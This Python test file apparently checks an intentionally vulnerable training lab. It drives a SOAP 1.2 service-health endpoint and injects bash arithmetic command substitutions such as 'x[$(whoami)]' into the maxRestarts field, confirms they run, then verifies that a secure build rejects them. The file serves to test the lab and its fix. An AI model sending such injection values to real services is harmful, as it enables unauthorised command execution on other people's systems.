"""Lab 29 soap-health-threshold-bash, end to end through the NexaOps port (the gateway) with the operator's API key.

Reads the SOAP 1.2 WSDL, shows that a SOAP 1.1 envelope gets a VersionMismatch fault, runs a restart check, sends
the walkthrough's threshold (bash arithmetic runs whoami and solves the lab), then replays it against the secure
build and leaves the lab reset in vulnerable mode.
"""
from __future__ import annotations

from conftest import secure_then_restore

LAB = "soap-health-threshold-bash"
NS = "urn:nexaops:agent:health:v1"
ACTION = f"{NS}/CheckRestarts"


def body(limit, service="rabbitmq-server"):
    return f"<t:CheckRestarts><serviceName>{service}</serviceName><maxRestarts>{limit}</maxRestarts></t:CheckRestarts>"


def test_lab29_soap_health_threshold_bash(api, academy):
    academy.fresh(LAB)
    state = academy.status(LAB)
    assert state["deployed"] is True and state["agent_online"] is True

    wsdl = api.get("/soap/ServiceHealth?wsdl", auth=False)
    assert wsdl.status_code == 200 and "<soap12:binding" in wsdl.text and f'soapAction="{ACTION}"' in wsdl.text

    v11 = api.soap("ServiceHealth", NS, body(2), action=ACTION)
    assert v11.status_code == 500 and "<faultcode>soap:VersionMismatch</faultcode>" in v11.text
    assert "ServiceHealth accepts SOAP 1.2 only." in v11.text

    def check(limit, **kw):
        return api.soap("ServiceHealth", NS, body(limit), action=ACTION, version="1.2", **kw)

    ok = check(2)
    assert ok.status_code == 200 and ok.headers["Content-Type"].startswith("application/soap+xml"), ok.text
    assert "<status>ALERT</status>" in ok.text and "4 restarts in the last hour (allowed: 2)" in ok.text
    denied = check(2, password="nxo_live_" + "0" * 32)
    assert denied.status_code == 500 and "Authentication failed" in denied.text

    separator = check("3; whoami")
    assert separator.status_code == 200 and "syntax error" in separator.text
    assert not academy.status(LAB)["agent_solved"]
    probe = check("x[$(id)]")
    assert "uid=10001(svc-agent)" in probe.text, probe.text

    exploit = check("x[$(whoami)]")
    assert exploit.status_code == 200 and "<status>ALERT</status>" in exploit.text, exploit.text
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = check("x[$(whoami)]")
        assert blocked.status_code == 500 and "<soap:Value>soap:Sender</soap:Value>" in blocked.text
        assert "maxRestarts must be a whole number from 0 to 9999." in blocked.text

    def still_works():
        assert "<status>ALERT</status>" in check(2).text

    secure_then_restore(academy, LAB, replay, still_works=still_works)
